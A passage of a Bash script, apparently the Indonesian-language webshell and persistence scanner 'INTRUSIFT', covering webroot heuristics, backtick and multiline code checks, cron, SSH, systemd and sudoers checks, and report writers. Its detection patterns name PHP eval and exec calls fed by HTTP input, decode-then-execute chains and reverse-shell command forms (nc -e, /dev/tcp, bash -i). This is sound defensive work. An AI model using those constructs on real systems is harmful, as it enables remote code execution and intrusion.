      add_finding MEDIUM heuristik "${root}/${f#./}" 0 ENV_FILE "nama: ${f##*/}" \
        "File .env di webroot berisi kredensial — pastikan ditolak oleh webserver."
    done < <(find . -maxdepth 3 -name .env -type f -print0 2>>"$ERRLOG")
  fi
  # direktori .git terekspos
  if (( DO_HEUR )) && [[ -d .git ]]; then
    add_finding MEDIUM heuristik "${root}/.git" 0 GIT_EXPOSED "direktori .git" \
      "Direktori .git bisa diakses dari webroot — seluruh source bisa diunduh."
  fi
  # poliglot: image berisi kode PHP
  if (( DO_HEUR )); then
    local imgfile
    while IFS= read -r -d '' imgfile; do
      add_finding HIGH heuristik "${root}/${imgfile#./}" 0 PHP_IN_IMAGE "header: <?php di file media" \
        "Kode PHP ditemukan di dalam file gambar/PDF — poliglot upload."
    done < <(find . -type f \( -iname '*.jpg' -o -iname '*.jpeg' -o -iname '*.png' -o -iname '*.gif' -o -iname '*.bmp' -o -iname '*.webp' -o -iname '*.pdf' \) -size -"${MAX_FILE_MB}M" -print0 2>>"$ERRLOG" | xargs -0 -r grep -l -Z -a -E -- '<\?php|<\?=' 2>>"$ERRLOG")
    # GIF89a di file PHP (poliglot terbalik) — hanya di awal baris pertama,
    # bukan kemunculan "GIF89a" di tabel MIME kode sah (mis. sniffing library)
    while IFS= read -r -d '' imgfile; do
      add_finding HIGH heuristik "${root}/${imgfile#./}" 0 POLYGLOT_HEADER "header: GIF89a di file PHP" \
        "File .php diawali magic byte GIF — menyamar sebagai gambar."
    done < <(find . -type f \( -iname '*.php' -o -iname '*.phtml' \) -size -"${MAX_FILE_MB}M" -print0 2>>"$ERRLOG" | xargs -0 -r grep -l -Z -a -E -- '^[[:space:]]{0,4}(GIF89a|GIF87a)' 2>>"$ERRLOG")
  fi
  # file web yang baru dimodifikasi
  if (( DO_HEUR )) && [[ "$RECENT_DAYS" =~ ^[0-9]+$ ]] && (( RECENT_DAYS > 0 )); then
    while IFS= read -r -d '' f; do
      (( RECENTCOUNT >= 60 )) && break
      local rel=${f#./} mtime
      mtime=$(stat -c '%y' "$f" 2>/dev/null | cut -d'.' -f1)
      add_finding INFO heuristik "${root}/${rel}" 0 RECENT_FILES "mtime: $mtime" \
        "Skrip web dimodifikasi ${RECENT_DAYS} hari terakhir (triase: apakah sesuai deployment?)."
      RECENTCOUNT=$((RECENTCOUNT+1))
    done < <(find . -type f \( -name '*.php' -o -name '*.phtml' -o -name '*.jsp' -o -name '*.jspx' -o -name '*.asp' -o -name '*.aspx' -o -name '*.py' -o -name '*.pl' -o -name '.htaccess' \) -size -"${MAX_FILE_MB}M" -newermt "${RECENT_DAYS} days ago" -print0 2>>"$ERRLOG")
  fi
  return 0
}

# ----------------------------------------------------------------------------
# Lapisan multiline (flatline): pola lintas-baris utk evasi whitespace/newline
# ----------------------------------------------------------------------------
flatline_scan() {
  local root=$1
  [[ -s "$SUSALL" ]] || return 0
  local f snip
  local FL_EXEC_INPUT='(eval|assert|system|shell_exec|passthru|exec|popen|proc_open)\s*\(.{0,48}\$_(GET|POST|REQUEST|COOKIE|FILES|SERVER)'
  local FL_DECODE_EXEC='(base64_decode|gzinflate|gzuncompress|str_rot13|hex2bin|atob)\s*\(.{0,48}(eval|assert|system|exec|shell_exec|passthru|proc_open)\s*\('
  while IFS= read -r -d '' f; do
    [[ -n "${CRITLINK[$f]:-}" ]] && continue   # sudah tertangkap dlm satu baris
    if snip=$(LC_ALL=C tr '\n\r' '  ' < "$f" 2>>"$ERRLOG" | grep -oE -m1 -- "$FL_EXEC_INPUT"); then
      add_finding CRITICAL php "${root}/${f#./}" 0 MULTILINE_EXEC_INPUT "${snip:0:180}" \
        "Eksekusi + input HTTP dipisah baris (evasi inspeksi satu-baris) — RCE."
    fi
    if snip=$(LC_ALL=C tr '\n\r' '  ' < "$f" 2>>"$ERRLOG" | grep -oE -m1 -- "$FL_DECODE_EXEC"); then
      add_finding CRITICAL php "${root}/${f#./}" 0 MULTILINE_DECODE_EXEC "${snip:0:180}" \
        "Rantai decode -> eksekusi dipisah baris — payload tersembunyi."
    fi
  done < "$SUSALL"
  return 0
}

# ----------------------------------------------------------------------------
# Eksekusi backtick operator: hanya bermakna di file PHP (di shell script,
# backtick adalah sintaks normal; di JS adalah template literal)
# ----------------------------------------------------------------------------
backtick_scan() {
  local root=$1
  [[ -s "$SUSALL" ]] || return 0
  local f h p ln snip rest
  local BT_IN='`[^`]{0,80}\$_(GET|POST|REQUEST|COOKIE|FILES)'
  local BT_VR='`[^`]{0,80}\$\w+'
  while IFS= read -r -d '' f; do
    grep -aq -- '<?php' "$f" 2>>"$ERRLOG" || continue
    mapfile -t HITS < <(grep -H -E -i -n -a -- "$BT_IN" "$f" 2>>"$ERRLOG")
    for h in "${HITS[@]}"; do
      p=${h%%:*}; rest=${h#*:}; ln=${rest%%:*}; snip=${rest#*:}
      [[ $ln =~ ^[0-9]+$ ]] || { ln=0; snip=$rest; }
      [[ $snip =~ ^[[:space:]]*(\*|//|#) ]] && continue   # baris komentar/PHPDoc
      add_finding CRITICAL php "${root}/${f#./}" "$ln" BACKTICK_INPUT "$snip" \
        "Eksekusi backtick dengan input HTTP (setara shell_exec) — RCE."
      CRITLINK[${f}]=1
    done
    mapfile -t HITS < <(grep -H -E -i -n -a -- "$BT_VR" "$f" 2>>"$ERRLOG")
    for h in "${HITS[@]}"; do
      p=${h%%:*}; rest=${h#*:}; ln=${rest%%:*}; snip=${rest#*:}
      [[ $ln =~ ^[0-9]+$ ]] || { ln=0; snip=$rest; }
      [[ $snip =~ ^[[:space:]]*(\*|//|#) ]] && continue   # baris komentar/PHPDoc
      add_finding MEDIUM php "${root}/${f#./}" "$ln" BACKTICK_VAR "$snip" \
        "Eksekusi backtick dengan variabel (triase: shell exec)."
    done
  done < <(xargs -0 -r grep -lZ -E -i -a -e '`' < "$SUSALL" 2>>"$ERRLOG")
  return 0
}

# ----------------------------------------------------------------------------
# Korelasi kontekstual: gabungan indikator per-file (input/decode/eksekusi/tulis)
# Fungsi berisiko saja ≠ malware; kombinasi yang menaikkan risiko.
# ----------------------------------------------------------------------------
correlate_root() {
  local root=$1
  [[ -s "$SUSALL" ]] || return 0
  local -A S_E=() S_I=() S_D=() S_W=() S_ALL=()
  local f vendor sev note rule
  local PAT_CE1='[^.a-zA-Z0-9_:>](eval|assert|system|shell_exec|passthru|exec|popen|proc_open)\s*\(|Runtime\s*\.\s*getRuntime|Process\.Start|child_process|os\.system|subprocess\.'
  local PAT_CE2='^(eval|assert|system|shell_exec|passthru|exec|popen|proc_open)\s*\('
  local PAT_CI='\$_(GET|POST|REQUEST|COOKIE|FILES)|request\.getParameter|Request\[|Request\(|\bparam\(|sys\.argv|os\.environ|req\.(body|query|params)|\bargv\b'
  local PAT_CD='base64_decode|gzinflate|gzuncompress|str_rot13|hex2bin|atob\(|b64decode'
  local PAT_CW='file_put_contents|fwrite|fputs|move_uploaded_file|SaveToFile|writeFileSync'
  while IFS= read -r -d '' f; do S_E["$f"]=1; S_ALL["$f"]=1; done < <(xargs -0 -r grep -lZ -E -i -a -- "$PAT_CE1" < "$SUSALL" 2>>"$ERRLOG"; xargs -0 -r grep -lZ -E -i -a -- "$PAT_CE2" < "$SUSALL" 2>>"$ERRLOG")
  while IFS= read -r -d '' f; do S_I["$f"]=1; S_ALL["$f"]=1; done < <(xargs -0 -r grep -lZ -E -i -a -- "$PAT_CI" < "$SUSALL" 2>>"$ERRLOG")
  while IFS= read -r -d '' f; do S_D["$f"]=1; S_ALL["$f"]=1; done < <(xargs -0 -r grep -lZ -E -i -a -- "$PAT_CD" < "$SUSALL" 2>>"$ERRLOG")
  while IFS= read -r -d '' f; do S_W["$f"]=1; S_ALL["$f"]=1; done < <(xargs -0 -r grep -lZ -E -i -a -- "$PAT_CW" < "$SUSALL" 2>>"$ERRLOG")
  for f in "${!S_ALL[@]}"; do
    [[ -n "${CRITLINK[$f]:-}" ]] && continue   # CRIT input-linked sudah ada -> korelasi redundan
    # lewati bundle/minified/vendor: hampir selalu kode upstream, bukan hasil suntikan
    [[ $f =~ (/vendor/|/node_modules/|/js/dist/|/build/|\.min\.(js|mjs|cjs)$) ]] && continue
    local fsz; fsz=$(stat -c%s "${root}/${f#./}" 2>/dev/null || echo 0)
    (( fsz > 524288 )) && continue             # >512KB = bundel aset
    local e=${S_E[$f]:-0} i=${S_I[$f]:-0} dd=${S_D[$f]:-0} w=${S_W[$f]:-0}
    rule=""; sev=HIGH; note=""
    if (( e && i && dd )); then
      rule=CORR_FULL; sev=HIGH; note="Input + decoding + eksekusi dalam satu file — kombinasi layak triase serius (bisa pustaka sah); verifikasi manual."
    elif (( e && dd )); then
      rule=CORR_EXEC_DECODE; sev=HIGH; note="Eksekusi + decoding dalam satu file — payload terenkode berpotensi dijalankan."
    elif (( e && i )); then
      rule=CORR_EXEC_INPUT; sev=HIGH; note="Fungsi eksekusi + token input HTTP dalam satu file — korelasi lintas baris perlu ditinjau."
    elif (( w && dd )); then
      rule=CORR_WRITE_DECODE; sev=MEDIUM; note="Penulisan file + decoding dalam satu file — tinjau (dropper mungkin; umum di admin CMS)."
    elif (( w && i )); then
      rule=CORR_WRITE_INPUT; sev=MEDIUM; note="Penulisan file + token input dalam satu file — tinjau (umum di form admin CMS)."
    else
      continue
    fi
    vendor=0
    [[ $f == */vendor/* || $f == */node_modules/* ]] && { vendor=1; sev=MEDIUM; }
    add_finding "$sev" korrelasi "${root}/${f#./}" 0 "$rule" "indikator: exec=$e input=$i decode=$dd write=$w" "$note"
  done
  return 0
}

# ----------------------------------------------------------------------------
# Scan satu webroot: find -> prefilter -> nama -> aturan -> flatline -> korelasi
# ----------------------------------------------------------------------------
scan_root() {
  local root=$1 idx=$2
  hdr "Scan webroot: $root"
  if [[ ! -d "$root" ]]; then
    warn "Webroot tidak ada, dilewati: $root"
    return 0
  fi
  pushd "$root" >/dev/null 2>&1 || { warn "Tidak bisa masuk: $root"; return 0; }

  # 1) Daftar kandidat file skrip web
  : > "$FILES_LIST"
  find . -type d \( -name .git -o -name node_modules -o -name .svn \) -prune -o \
       -type f \( -name '*.php' -o -name '*.php3' -o -name '*.php4' -o -name '*.php5' -o -name '*.php7' -o -name '*.phtml' -o -name '*.pht' -o -name '*.inc' \
        -o -name '*.jsp' -o -name '*.jspx' -o -name '*.asp' -o -name '*.aspx' -o -name '*.ascx' -o -name '*.ashx' -o -name '*.asa' -o -name '*.cer' \
        -o -name '*.py' -o -name '*.pl' -o -name '*.cgi' -o -name '*.sh' \
        -o -name '*.js' -o -name '*.mjs' -o -name '*.cjs' \) \
       -size -"${MAX_FILE_MB}M" -print0 2>>"$ERRLOG" > "$FILES_LIST"
  local nfiles
  nfiles=$(tr '\0' '\n' < "$FILES_LIST" | grep -c . || true)
  FILES_TOTAL=$((FILES_TOTAL + nfiles))
  okm "Kandidat file skrip: $nfiles"

  # 2) Daftar semua file utk heuristik nama (bukan hanya ekstensi skrip)
  : > "${ALLLIST}"
  find . -type d \( -name .git -o -name node_modules -o -name .svn \) -prune -o \
       -type f -size -"${MAX_FILE_MB}M" -print0 2>>"$ERRLOG" > "$ALLLIST"

  # 3) Prefilter keyword -> file tersangka (daftar NUL utk xargs -0)
  : > "$SUSALL"
  if [[ -s "$FILES_LIST" ]]; then
    xargs -0 -r grep -l -E -i -a -- "$PRE_FILTER" < "$FILES_LIST" 2>>"$ERRLOG" \
      | sort -u | tr '\n' '\0' > "$SUSALL" || true
  fi
  local nsus
  nsus=$(tr '\0' '\n' < "$SUSALL" | grep -c . || true)
  okm "File tersangka (prefilter keyword): $nsus"

  # 4) Heuristik nama pada SEMUA file
  if (( DO_HEUR )); then
    while IFS= read -r -d '' f; do
      name_checks "${f#./}"
    done < "$ALLLIST"
    webroot_extras "$root"
  fi

  # 5) Terapkan aturan pada file tersangka
  declare -gA CRITLINK=()   # file dgn temuan CRIT terhubung-input (supresi dup korelasi/flatline)
  if [[ -s "$SUSALL" ]]; then
    local i rule re hits h p ln snip sev
    # aturan triase kelas-tinggi ini sering false positive di kode dependency;
    # di bawah /vendor/ atau /node_modules/ sev HIGH diturunkan ke MEDIUM
    local VENDOR_SOFT=" SYSTEM_STANDALONE EXEC_STANDALONE SHELLFUNCS DROPPER DECODE_FUNCS OBF_MISC CHAIN_CHR "
    local CRIT_LINKED=" EVAL_INPUT ASSERT_INPUT SUPERGLOBAL_CALL VARFUNC_INPUT CMD_INPUT INCLUDE_INPUT WRITE_INPUT UPLOAD_INPUT CALLUSER_RCE DECODE_INPUT EVAL_DECODE_CHAIN BACKTICK_INPUT JS_EXEC_INPUT ASPX_PROC_REQ "
    local repat extcat
    for i in "${!RULE_ID[@]}"; do
      rule=${RULE_ID[$i]}; re=${RULE_RE[$i]}
      # satu aturan boleh berisi beberapa pola dipisah '@' (mis. kelas + awal-baris)
      IFS='@' read -ra REPAT <<< "$re"
      for repat in "${REPAT[@]}"; do
        HITS=()
        mapfile -t HITS < <(xargs -0 -r grep -H -E -i -n -a -- "$repat" < "$SUSALL" 2>>"$ERRLOG")
        for h in "${HITS[@]}"; do
          p=${h%%:*}; rest=${h#*:}; ln=${rest%%:*}; snip=${rest#*:}
          if [[ ! $ln =~ ^[0-9]+$ ]]; then ln=0; snip=$rest; fi
          # scoping bahasa: aturan kategori bahasa hanya utk ekstensi yang cocok
          case "$p" in
            *.js|*.mjs|*.cjs)        extcat=js ;;
            *.jsp|*.jspx)            extcat=jsp ;;
            *.asp|*.aspx|*.ascx|*.ashx|*.asa|*.cer) extcat=asp ;;
            *.py)                    extcat=pypl ;;
            *.pl|*.cgi)              extcat=pypl ;;
            *)                       extcat=php ;;
          esac
          case "${RULE_CAT[$i]}" in
            php|jsp|asp|pypl|js) [[ "$extcat" == "${RULE_CAT[$i]}" ]] || continue ;;
          esac
          sev=${RULE_SEV[$i]}
          if [[ $sev == HIGH && $VENDOR_SOFT == *" $rule "* && $p == */vendor/* || $sev == HIGH && $VENDOR_SOFT == *" $rule "* && $p == */node_modules/* ]]; then
            sev=MEDIUM
          fi
          [[ $sev == CRITICAL && $CRIT_LINKED == *" $rule "* ]] && CRITLINK[$p]=1
          add_finding "$sev" "${RULE_CAT[$i]}" "${root}/${p#./}" "$ln" "$rule" "$snip" "${RULE_NOTE[$i]}"
        done
      done
    done
  fi

  # 6) Eksekusi backtick (scope PHP)
  backtick_scan "$root"

  # 7) Lapisan multiline (flatline) utk variasi lintas-baris
  flatline_scan "$root"

  # 8) Korelasi kontekstual lintas-indikator per file
  correlate_root "$root"

  popd >/dev/null 2>&1 || true
  return 0
}

# ----------------------------------------------------------------------------
# Pemeriksaan persistence DFIR (semua via $SYSROOT supaya bisa cek image mount)
# ----------------------------------------------------------------------------
pfile() { local p="$1"; if [[ "$SYSROOT" == "/" ]]; then printf '%s' "$p"; else printf '%s%s' "$SYSROOT" "$p"; fi; }

grep_persist() {
  # grep_persist LABEL PATTERN FILES... — lapor HIGH jika pattern cocok
  local label=$1 pat=$2; shift 2
  local f h p ln snip rest
  for f in "$@"; do
    [[ -f "$f" ]] || continue
    mapfile -t HITS < <(grep -H -E -i -n -a -- "$pat" -- "$f" 2>>"$ERRLOG")
    for h in "${HITS[@]}"; do
      p=${h%%:*}; rest=${h#*:}; ln=${rest%%:*}; snip=${rest#*:}
      [[ $ln =~ ^[0-9]+$ ]] || { ln=0; snip=$rest; }
      add_finding HIGH persistence "$p" "$ln" "$label" "$snip" \
        "Keyword mencurigakan di file persistence — verifikasi apakah ini pekerjaan admin yang sah."
    done
  done
  return 0
}

persist_cron() {
  hdr "Persistence: cron"
  local cf
  local cand=()
  cand+=("$(pfile /etc/crontab)")
  for cf in $(pfile /etc/cron.d)/* ; do [[ -f "$cf" ]] && cand+=("$cf"); done
  for cf in $(pfile /var/spool/cron)/* $(pfile /var/spool/cron/crontabs)/* ; do [[ -f "$cf" ]] && cand+=("$cf"); done
  for cf in $(pfile /etc/cron.hourly)/* $(pfile /etc/cron.daily)/* $(pfile /etc/cron.weekly)/* $(pfile /etc/cron.monthly)/* ; do [[ -f "$cf" ]] && cand+=("$cf"); done
  grep_persist CRON_SUSPICIOUS "$PK_SUSPECT" "${cand[@]}"
  # @reboot -> MEDIUM
  local f h p ln snip rest
  for f in "${cand[@]}"; do
    [[ -f "$f" ]] || continue
    mapfile -t HITS < <(grep -H -n -E -- '@reboot' -- "$f" 2>>"$ERRLOG")
    for h in "${HITS[@]}"; do
      p=${h%%:*}; rest=${h#*:}; ln=${rest%%:*}; snip=${rest#*:}
      add_finding MEDIUM persistence "$p" "$ln" CRON_REBOOT "$snip" \
        "Entri @reboot di cron — verifikasi pemilik dan perintahnya."
    done
  done
  okm "Cek cron selesai ($(pfile /etc/cron.d) dll.)"
}

persist_ssh() {
  hdr "Persistence: SSH authorized_keys"
  local d f
  while IFS= read -r -d '' f; do
    mapfile -t HITS < <(grep -H -n -a -E -- 'command=|no-pty|permitopen|environment=' -- "$f" 2>>"$ERRLOG")
    local h p ln snip rest
    for h in "${HITS[@]}"; do
      p=${h%%:*}; rest=${h#*:}; ln=${rest%%:*}; snip=${rest#*:}
      add_finding MEDIUM persistence "$p" "$ln" SSH_FORCED_CMD "$snip" \
        "authorized_keys dengan forced command — cek apakah dikenal (bisa sah utk git/rsync)."
    done
    local mt
    mt=$(stat -c '%y' "$f" 2>/dev/null | cut -d'.' -f1)
    add_finding INFO persistence "$f" 0 SSH_KEY_FILE "mtime: $mt" \
      "File authorized_keys (catat mtime; mtime aneh = dicurigai)."
  done < <(find "$(pfile /root/.ssh)" "$(pfile /home)"/*/\.ssh -maxdepth 1 -type f -name 'authorized_keys*' -print0 2>>"$ERRLOG")
  okm "Cek SSH keys selesai"
}

persist_systemd() {
  hdr "Persistence: systemd / init / rc"
  local f
  # unit /etc: keyword hanya pada baris Exec*/Environment/OnCalendar (kurangi FP dari baris komentar)
  while IFS= read -r -d '' f; do
    mapfile -t HITS < <(awk -v pat="$PK_EXEC" 'tolower($0) ~ pat && $0 ~ /^[[:space:]]*(Exec|Environment|OnCalendar)/ {print FNR ":" $0}' "$f" 2>>"$ERRLOG")
    local h ln snip
    for h in "${HITS[@]}"; do
      ln=${h%%:*}; snip=${h#*:}
      add_finding HIGH persistence "$f" "$ln" SYSTEMD_SUSPICIOUS "$snip" \
        "Baris Exec*/Environment unit systemd memuat keyword mencurigakan — verifikasi apakah pekerjaan admin yang sah."
    done
    local mt
    mt=$(stat -c '%y' "$f" 2>/dev/null | cut -d'.' -f1)
    add_finding INFO persistence "${f}" 0 SYSTEMD_UNIT "mtime: $mt" \
      "Unit di /etc/systemd/system (triase: unit dikenal?)."
  done < <(find "$(pfile /etc/systemd/system)" -maxdepth 2 \( -name '*.service' -o -name '*.timer' \) -type f -print0 2>>"$ERRLOG")
  # /usr/lib/systemd/system: hanya cek baris Exec (tanpa listing, bisa ratusan)
  while IFS= read -r -d '' f; do
    mapfile -t HITS < <(awk -v pat="$PK_EXEC" 'tolower($0) ~ pat && $0 ~ /^[[:space:]]*Exec/ {print FNR ":" $0}' "$f" 2>>"$ERRLOG")
    local h2 ln2 snip2
    for h2 in "${HITS[@]}"; do
      ln2=${h2%%:*}; snip2=${h2#*:}
      add_finding HIGH persistence "$f" "$ln2" SYSTEMD_SUSPICIOUS "$snip2" \
        "Baris Exec unit systemd memuat keyword mencurigakan — verifikasi."
    done
  done < <(find "$(pfile /usr/lib/systemd/system)" -maxdepth 1 -name '*.service' -type f -size -2M -print0 2>>"$ERRLOG")
  # rc.local & init.d
  grep_persist RC_SUSPICIOUS "$PK_SUSPECT" "$(pfile /etc/rc.local)" "$(pfile /etc/rc.d/rc.local)"
  while IFS= read -r -d '' f; do
    grep_persist INITD_SUSPICIOUS "$PK_INIT" "$f"
  done < <(find "$(pfile /etc/init.d)" -maxdepth 1 -type f -print0 2>>"$ERRLOG")
  okm "Cek systemd/rc selesai"
}

persist_misc() {
  hdr "Persistence: preload, passwd, sudoers, tmp"
  # ld.so.preload — rootkit loader
  local lp; lp="$(pfile /etc/ld.so.preload)"
  if [[ -s "$lp" ]]; then
    while IFS= read -r ln; do
      [[ -n "$ln" ]] && add_finding CRITICAL persistence "$lp" 0 LD_PRELOAD "$ln" \
        "/etc/ld.so.preload berisi entri — indikasi kuat rootkit (library hijack)."
    done < "$lp"
  fi
  # uid 0 selain root
  local pw; pw="$(pfile /etc/passwd)"
  if [[ -f "$pw" ]]; then
    local bad
    bad=$(awk -F: '($3==0 && $1!="root"){print $1}' "$pw" 2>>"$ERRLOG")
    if [[ -n "$bad" ]]; then
      add_finding CRITICAL persistence "$pw" 0 PASSWD_UID0 "$bad" \
        "Akun selain root dengan UID 0 — jalur akses root tersembunyi."
    fi
  fi
  # sudoers NOPASSWD
  local sf
  while IFS= read -r -d '' sf; do
    mapfile -t HITS < <(grep -H -n -a -E -- 'NOPASSWD' -- "$sf" 2>>"$ERRLOG")
    local h p ln snip rest
    for h in "${HITS[@]}"; do
      p=${h%%:*}; rest=${h#*:}; ln=${rest%%:*}; snip=${rest#*:}
      add_finding MEDIUM persistence "$p" "$ln" SUDOERS_NOPASSWD "$snip" \
        "sudo NOPASSWD — verifikasi pemilik entri."
    done
  done < <(find "$(pfile /etc/sudoers.d)" -maxdepth 1 -type f -print0 2>>"$ERRLOG" ; printf '%s\0' "$(pfile /etc/sudoers)")
  # sshd_config
  if [[ -f "$(pfile /etc/ssh/sshd_config)" ]]; then
    mapfile -t HITS < <(grep -n -i -E -- '^\s*PermitRootLogin\s+(yes|without-password|prohibit-password)' "$(pfile /etc/ssh/sshd_config)" 2>>"$ERRLOG")
    local h snip
    for h in "${HITS[@]}"; do
      snip=${h#*:}
      add_finding LOW persistence "$(pfile /etc/ssh/sshd_config)" "${h%%:*}" SSHD_ROOT_LOGIN "$snip" \
        "PermitRootLogin aktif — perkeras bila tidak disengaja."
    done
  fi
  # file executable/skrip di tmp
  local d f cnt=0
  for d in /tmp /var/tmp /dev/shm; do
    while IFS= read -r -d '' f; do
      (( cnt >= 100 )) && break 2
      add_finding HIGH persistence "$f" 0 TMP_EXEC "exec/script di $d" \
        "File executable/skrip di direktori temporary — lokasi favorit malware."
      cnt=$((cnt+1))
    done < <(find "$(pfile "$d")" -maxdepth 2 -type f \( -perm -u+x -o -name '*.sh' -o -name '*.py' -o -name '*.pl' -o -name '*.php' \) -print0 2>>"$ERRLOG")
  done
  okm "Cek preload/passwd/sudoers/tmp selesai"
}

check_processes() {
  (( DO_PROC )) || return 0
  [[ "$SYSROOT" == "/" ]] || return 0
  hdr "Proses live (reverse shell / tunnel)"
  command -v ps >/dev/null 2>&1 || { warn "ps tidak tersedia"; return 0; }
  local hits
  hits=$(ps -eo args= 2>/dev/null | grep -E '(n[c] +-.*[e]|/dev/tc[p]/|bash +-i +>&|python[0-9]? +-c +.*socket|socat +-|perl +-e +.*socket)' | grep -v 'grep -E' || true)
  if [[ -n "$hits" ]]; then
    while IFS= read -r ln; do
      add_finding CRITICAL persistence "process" 0 PROC_REVSHELL "$ln" \
        "Proses berpola reverse shell/tunnel — verifikasi PID dan parent-nya (ps -ef --forest)."
    done <<< "$hits"
  else
    okm "Tidak ada pola proses mencurigakan"
  fi
  return 0
}

run_persistence() {
  persist_cron
  persist_ssh
  persist_systemd
  persist_misc
  check_processes
  return 0
}

# ----------------------------------------------------------------------------
# Penulis output: TXT / JSON / CSV / HTML
# ----------------------------------------------------------------------------
write_txt() {
  local host now i
  host=$(hostname 2>/dev/null || echo 'unknown')
  now=$(date '+%Y-%m-%d %H:%M:%S %z')
  {
    printf '================================================================\n'
    printf ' LAPORAN INTRUSIFT v%s — Linux Threat Detection & Digital Forensics\n' "$VERSION"
    printf '================================================================\n'
    printf ' Host          : %s\n' "$host"
    printf ' Waktu scan    : %s\n' "$now"
    printf ' Webroot       : %s\n' "${WEBROOTS[*]}"
    printf ' Sysroot       : %s\n' "$SYSROOT"
    printf ' File kandidat : %s\n' "${FILES_TOTAL:-0}"
    printf '%s\n' '---------------------------------------------------------------'
    printf ' RINGKASAN: CRITICAL=%d HIGH=%d MEDIUM=%d LOW=%d INFO=%d (total %d)\n' \
      "$N_CRIT" "$N_HIGH" "$N_MED" "$N_LOW" "$N_INFO" "$TOTAL_FINDINGS"
    (( CAPPED )) && printf ' (batas temuan %d tercapai — hasil dipangkas, jalankan scan terarah)\n' "$MAX_FINDINGS"
    printf '================================================================\n\n'

    local sev
    for sev in "${SEV_ORDER[@]}"; do
      local n; n=$(sev_count "$sev")
      (( n == 0 )) && continue
      printf '%s\n' '---------------------------------------------------------------'
      printf '[%s] %d temuan\n' "$sev" "$n"
      printf '%s\n' '---------------------------------------------------------------'
      for i in "${!F_SEV[@]}"; do
        [[ "${F_SEV[$i]}" == "$sev" ]] || continue
        printf '\n  %s  %s:%s  [aturan: %s | kategori: %s]\n' "$sev" "${F_FILE[$i]}" "${F_LINE[$i]}" "${F_RULE[$i]}" "${F_CAT[$i]}"
        [[ -n "${F_SNIP[$i]}" ]] && printf '    cuplikan : %s\n' "${F_SNIP[$i]}"
        printf '    arti    : %s\n' "${F_NOTE[$i]}"
      done
      printf '\n'
    done

    if (( TOTAL_FINDINGS == 0 )); then
      printf 'Tidak ada temuan. Tetap lakukan pemeriksaan berkala.\n\n'
    fi

    printf '================================================================\n'
    printf ' LANGKAH TRIASE CEPAT\n'
    printf '================================================================\n'
    printf ' 1. Mulai dari temuan CRITICAL (input HTTP -> eval/exec/write).\n'
    printf ' 2. Cek mtime:  stat FILE      — bandingkan dgn tanggal deploy.\n'
    printf ' 3. Isolasi: berhentikan webserver / blok file via .htaccess atau nginx deny.\n'
    printf ' 4. Cari proses:  ps -ef --forest ; lsof +D /var/tmp\n'
    printf ' 5. Bandingkan dengan deployment bersih (git diff / backup) sebelum menghapus.\n'
    printf ' 6. Rotasi kredensial (DB, wp-admin, SSH) — asumsikan sudah bocor.\n'
    printf ' 7. Simpan bukti dulu (copy + sha256sum) sebelum membersihkan.\n'
    printf '================================================================\n'
  } > "$OUT_TXT"
  return 0
}

write_csv() {
  local i
  printf 'severity,category,file,line,rule,snippet,note\n' > "$OUT_CSV"
  for sev in "${SEV_ORDER[@]}"; do
    for i in "${!F_SEV[@]}"; do
      [[ "${F_SEV[$i]}" == "$sev" ]] || continue
      printf '%s,%s,%s,%s,%s,%s,%s\n' \
        "$sev" "$(csv_esc "${F_CAT[$i]}")" "$(csv_esc "${F_FILE[$i]}")" \
        "${F_LINE[$i]}" "$(csv_esc "${F_RULE[$i]}")" "$(csv_esc "${F_SNIP[$i]}")" \
        "$(csv_esc "${F_NOTE[$i]}")" >> "$OUT_CSV"
    done
  done
  return 0
}

write_json() {
  local host now i
  host=$(hostname 2>/dev/null || echo 'unknown')
  now=$(date '+%Y-%m-%dT%H:%M:%S%z')
  {
    printf '{\n'
    printf '  "tool": "intrusift",\n  "version": "%s",\n' "$VERSION"
    printf '  "generated": "%s",\n  "host": "%s",\n' "$now" "$(json_esc "$host")"
    printf '  "sysroot": "%s",\n' "$(json_esc "$SYSROOT")"
    printf '  "webroots": ['
    for i in "${!WEBROOTS[@]}"; do
      (( i > 0 )) && printf ', '
      printf '"%s"' "$(json_esc "${WEBROOTS[$i]}")"
    done
    printf '],\n'
    printf '  "files_scanned": %s,\n' "${FILES_TOTAL:-0}"
    printf '  "summary": {"CRITICAL": %d, "HIGH": %d, "MEDIUM": %d, "LOW": %d, "INFO": %d, "total": %d, "capped": %s},\n' \
      "$N_CRIT" "$N_HIGH" "$N_MED" "$N_LOW" "$N_INFO" "$TOTAL_FINDINGS" "$CAPPED"
    printf '  "findings": ['
    local first=1 sev
    for sev in "${SEV_ORDER[@]}"; do
      for i in "${!F_SEV[@]}"; do
        [[ "${F_SEV[$i]}" == "$sev" ]] || continue
        (( first )) || printf ','
        first=0
        printf '\n    {"severity": "%s", "category": "%s", "file": "%s", "line": %s, "rule": "%s", "snippet": "%s", "note": "%s"}' \
          "$sev" "$(json_esc "${F_CAT[$i]}")" "$(json_esc "${F_FILE[$i]}")" "${F_LINE[$i]}" \
          "$(json_esc "${F_RULE[$i]}")" "$(json_esc "${F_SNIP[$i]}")" "$(json_esc "${F_NOTE[$i]}")"
      done
    done
    printf '\n  ]\n}\n'
  } > "$OUT_JSON"
  return 0
}

write_html() {
  local host now i sev n cls
  host=$(hostname 2>/dev/null || echo 'unknown')
  now=$(date '+%Y-%m-%d %H:%M:%S %z')
  {
    printf '<!DOCTYPE html>\n<html lang="id">\n<head>\n<meta charset="utf-8">\n'
    printf '<meta name="viewport" content="width=device-width, initial-scale=1">\n'
    printf '<title>Laporan INTRUSIFT</title>\n<style>\n'
    printf 'body{font-family:system-ui,sans-serif;margin:0;padding:1rem;background:#0f172a;color:#e2e8f0}\n'
    printf 'main{max-width:60rem;margin:0 auto}\n'
    printf 'h1{font-size:clamp(1.3rem,4vw,2rem)}\n'
    printf '.cards{display:flex;flex-wrap:wrap;gap:.5rem;margin:1rem 0}\n'
    printf '.card{padding:.75rem 1rem;border-radius:.5rem;background:#1e293b;min-width:8rem;flex:1}\n'
    printf '.card b{display:block;font-size:1.6rem}\n'
    printf '.crit b{color:#f87171}.high b{color:#fb923c}.med b{color:#fbbf24}.low b{color:#94a3b8}.info b{color:#60a5fa}\n'
    printf '.tblwrap{overflow-x:auto}\ntable{border-collapse:collapse;width:100%%;font-size:.85rem}\n'
    printf 'th,td{text-align:left;padding:.45rem .6rem;border-bottom:1px solid #334155;white-space:normal}\n'
    printf 'th{background:#1e293b;position:sticky;top:0}\n'
    printf 'td.code{font-family:ui-monospace,monospace;max-width:22rem;overflow-wrap:anywhere;color:#a5b4fc}\n'
